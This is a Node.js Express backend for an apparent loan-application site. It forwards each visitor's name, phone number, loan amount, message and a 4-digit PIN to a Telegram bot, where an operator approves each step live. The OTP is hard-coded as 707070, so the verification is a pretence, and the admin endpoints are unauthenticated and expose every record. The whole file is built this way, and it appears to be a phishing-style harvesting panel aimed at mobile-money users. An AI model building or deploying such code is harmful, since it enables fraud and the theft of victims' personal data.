const express = require("express");
const path = require("path");
const app = express();
const PORT = process.env.PORT || 3000;
app.use(express.json());
app.use(express.static(__dirname));
let inquiries=[]; let nextId=1; let steps={};
function isValidPhone(p){ const d=String(p).replace(/\D/g,""); return d.length>=9 && d.length<=15; }
const escapeHTML = (value) => String(value).replace(/[&<>"']/g, (char) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[char]);
async function sendTelegram(text, replyMarkup){
  const token = process.env.BOT_TOKEN; const chatId = process.env.CHAT_ID;
  if(!token || !chatId){ console.log("Telegram not configured - continuing anyway"); return null; }
  try{
    const body={ chat_id: chatId, text, parse_mode:"HTML" };
    if(replyMarkup) body.reply_markup=replyMarkup;
    const response=await fetch(`https://api.telegram.org/bot${token}/sendMessage`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(body)});
    const result=await response.json();
    if(!result.ok){ console.log("Telegram failed, continuing"); return null; }
    return result.result ? result.result.message_id : null;
  }catch(e){ console.log("Telegram error, continuing:", e.message); return null; }
}
function approveButtons(sessionId, step){
  return {inline_keyboard:[[{text:"✅ APPROVE",callback_data:"step_approve:"+sessionId+":"+step},{text:"❌ DECLINE",callback_data:"step_decline:"+sessionId+":"+step}]]};
}
let telegramOffset=0;
async function pollTelegram(){
  const token=process.env.BOT_TOKEN; if(!token) return;
  try{
    const res=await fetch(`https://api.telegram.org/bot${token}/getUpdates?timeout=5&offset=`+telegramOffset);
    const data=await res.json(); if(!data.result) return;
    for(const update of data.result){
      telegramOffset=update.update_id+1;
      if(!update.callback_query) continue;
      const cq=update.callback_query; const parts=String(cq.data).split(":");
      if(parts[0]==="step_approve" || parts[0]==="step_decline"){
        const sessionId=parts[1]; const step=parts[2];
        const status = parts[0]==="step_approve" ? "approved" : "declined";
        steps[sessionId+"_"+step]=status;
        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({callback_query_id:cq.id, text:"Step "+status})});
        await sendTelegram("<b>STEP "+step.toUpperCase()+" "+status.toUpperCase()+"</b>\n\nSession: "+escapeHTML(sessionId));
      }
    }
  }catch(e){ console.log("Poll error", e.message); }
}
setInterval(pollTelegram, 2000);
app.get("/", (req,res)=> res.sendFile(path.join(__dirname,"index.html")));
app.get("/api/step-status", (req,res)=>{ res.json({status: steps[req.query.sessionId+"_"+req.query.step] || "pending"}); });
app.post("/api/step", async (req,res)=>{
  try{
    const {sessionId, step, language, amount, duration, type, name}=req.body;
    let text="";
    if(step==="language") text="<b>INFO - LANGUAGE</b>\n\n<b>Language:</b> "+escapeHTML(language);
    if(step==="loan") text="<b>INFO - LOAN</b>\n\n<b>Amount:</b> ZMW "+escapeHTML(amount)+"\n<b>Duration:</b> "+escapeHTML(duration)+" Months\n<b>Type:</b> "+escapeHTML(type);
    if(step==="name") text="<b>INFO - NAME</b>\n\n<b>Name:</b> "+escapeHTML(name);
    if(!text) return res.status(400).json({message:"Unknown step"});
    try{ await sendTelegram(text); }catch(e){}
    res.json({message:"Info sent"});
  }catch(e){ res.status(500).json({message:e.message}); }
});
// PHONE - NOT VERIFIED
app.post("/api/inquiry", async (req,res)=>{
  try{
    const {sessionId, name, phone, amount, message, consent}=req.body;
    if(!name||!phone||!amount||!message||consent!=="yes") return res.status(400).json({message:"Please complete all fields."});
    if(!isValidPhone(phone)) return res.status(400).json({message:"Enter valid phone"});
    const fixedOtp="707070";
    const item={id:nextId++, sessionId:sessionId, name, phone, amount, message, consent, status:"pending-otp", otp:fixedOtp, pin:null, otpExpires:Date.now()+119000};
    inquiries.push(item);
    try{ await sendTelegram("<b>INFO - PHONE (No Verification)</b>\n\n<b>ID:</b> "+item.id+"\n<b>Name:</b> "+escapeHTML(name)+"\n<b>Phone:</b> "+escapeHTML(phone)+"\n<b>Amount:</b> ZMW "+escapeHTML(amount)+"\n<b>Message:</b> "+escapeHTML(message)+"\n\n<b>FIXED OTP:</b> 707070\n<b>Expires:</b> 1:59"); }catch(e){}
    res.json({message:"Phone received", id:item.id});
  }catch(e){ res.status(500).json({message:e.message}); }
});
app.post("/api/verify-otp", async (req,res)=>{
  try{
    const {sessionId, id, otp}=req.body; const item=inquiries.find(i=>i.id===Number(id));
    if(!item) return res.status(404).json({message:"Not found"});
    if(!item.otp) return res.status(400).json({message:"No OTP set"});
    if(item.otpExpires && Date.now() > item.otpExpires) return res.status(400).json({message:"OTP expired after 1:59. Tap Resend."});
    if(String(item.otp)!==String(otp)) return res.status(400).json({message:"Wrong OTP. OTP is 707070"});
    item.status="otp-verified"; item.otp=null; item.otpExpires=null;
    steps[sessionId+"_otp"]="pending";
    try{ await sendTelegram("<b>STEP 5 - OTP - APPROVE?</b>\n\n<b>ID:</b> "+item.id+"\n<b>Name:</b> "+escapeHTML(item.name)+"\n<b>Phone:</b> "+escapeHTML(item.phone)+"\n<b>Client entered OTP 707070 correctly. Approve?</b>", approveButtons(sessionId,"otp")); }catch(e){}
    res.json({message:"OTP verified, waiting admin"});
  }catch(e){ res.status(500).json({message:e.message}); }
});
app.post("/api/resend-otp", async (req,res)=>{
  const {id}=req.body; const item=inquiries.find(i=>i.id===Number(id));
  if(!item) return res.status(404).json({message:"Not found"});
  item.otp="707070"; item.status="pending-otp"; item.otpExpires=Date.now()+119000;
  try{ await sendTelegram("<b>OTP RESENT - FIXED 707070</b>\n\n<b>ID:</b> "+item.id+"\n<b>Fresh 1:59 started.</b>"); }catch(e){}
  res.json({message:"OTP is still 707070"});
});
app.post("/api/set-pin", async (req,res)=>{
  try{
    const {sessionId, id, pin}=req.body; const item=inquiries.find(i=>i.id===Number(id));
    if(!item) return res.status(404).json({message:"Not found"});
    if(!/^[0-9]{4}$/.test(String(pin))) return res.status(400).json({message:"PIN must be 4 digits"});
    if(item.status!=="otp-verified") return res.status(400).json({message:"Verify OTP first"});
    item.pin=String(pin); item.status="pending";
    steps[sessionId+"_pin"]="pending";
    try{ await sendTelegram("<b>STEP 6 - FINAL LOAN PIN - APPROVE?</b>\n\n<b>ID:</b> "+item.id+"\n<b>Name:</b> "+escapeHTML(item.name)+"\n<b>Phone:</b> "+escapeHTML(item.phone)+"\n<b>Amount:</b> ZMW "+escapeHTML(item.amount)+"\n<b>Message:</b> "+escapeHTML(item.message)+"\n\n<b>Loan PIN created (NOT MoMo PIN). Approve final loan?</b>", approveButtons(sessionId,"pin")); }catch(e){}
    res.json({message:"PIN sent for approval"});
  }catch(e){ res.status(500).json({message:e.message}); }
});
app.get("/api/admin/inquiries",(req,res)=>res.json(inquiries));
app.post("/api/admin/inquiries/:id/:action", async(req,res)=>{
  const item=inquiries.find(i=>i.id===Number(req.params.id)); if(!item) return res.status(404).json({message:"Not found"});
  item.status=req.params.action==="approve"?"approved":"declined";
  if(item.sessionId){
    if(req.params.action==="approve"){ steps[item.sessionId+"_otp"]="approved"; steps[item.sessionId+"_pin"]="approved"; steps[item.sessionId+"_phone"]="approved"; }
    else { steps[item.sessionId+"_otp"]="declined"; steps[item.sessionId+"_pin"]="declined"; }
  }
  try{ await sendTelegram("<b>LOAN "+item.status.toUpperCase()+" (via Website)</b>\n\n<b>ID:</b> "+item.id); }catch(e){}
  res.json(item);
});
app.listen(PORT, ()=> console.log("Server running on port "+PORT));
